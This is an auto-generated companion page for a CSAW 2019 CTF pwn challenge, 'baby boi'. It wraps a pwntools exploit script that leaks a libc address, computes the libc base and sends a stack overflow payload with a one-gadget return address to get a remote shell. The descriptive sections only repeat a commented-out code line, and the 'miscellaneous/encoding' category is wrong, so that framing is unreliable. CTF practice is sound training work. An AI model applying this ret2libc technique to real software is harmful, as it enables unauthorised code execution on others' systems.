# baby boi 50

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-33691F2B78CB777D`
> Repository: perfectblue/ctf-writeups
> Original path: 2019/csaw-ctf-2019-quals/baby-boi-50/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/csaw-ctf-2019-quals/baby-boi-50/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2019
**Difficulty:** 

## Description

#r = process("./baby_boi", env={"LD_PRELOAD":"./libc-2.27.so"}) #context.log_level = 'debug' <REDACTED_FLAG>

## Concept

#r = process("./baby_boi", env={"LD_PRELOAD":"./libc-2.27.so"}) #context.log_level = 'debug' <REDACTED_FLAG>

## Objective

Use the documented baby boi 50 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- baby boi 50
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

#r = process("./baby_boi", env={"LD_PRELOAD":"./libc-2.27.so"}) #context.log_level = 'debug' <REDACTED_FLAG>

**Expected:** The script's inputs and assumptions match the target.

### exploitation: baby boi 50

Run the documented baby boi 50 script with challenge-specific values.

```python
from pwn import *

while True:
    r = remote("pwn.chal.csaw.io", 1005)
    #r = process("./baby_boi", env={"LD_PRELOAD":"./libc-2.27.so"})

    libc = ELF('./libc-2.27.so')
    bin = ELF('./baby_boi')

    r.recvuntil("am: ")
    leak = int(r.recvline().strip()[2:], 16)
    libcbase = leak - libc.symbols['printf']
    print hex(libcbase)
    poprdi = 0x0000000000400643
    ret = 0x0000000000400456

    #context.log_level = 'debug'

    print hex(libcbase + 0x4f2c5)
    payload = "A" * 40 + p64(libcbase + 0x10a38c)[:6]
    r.send(payload)
    r.send("\n")
    r.interactive()
    break

# <REDACTED_FLAG>
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2019/csaw-ctf-2019-quals/baby-boi-50/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/csaw-ctf-2019-quals/baby-boi-50/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
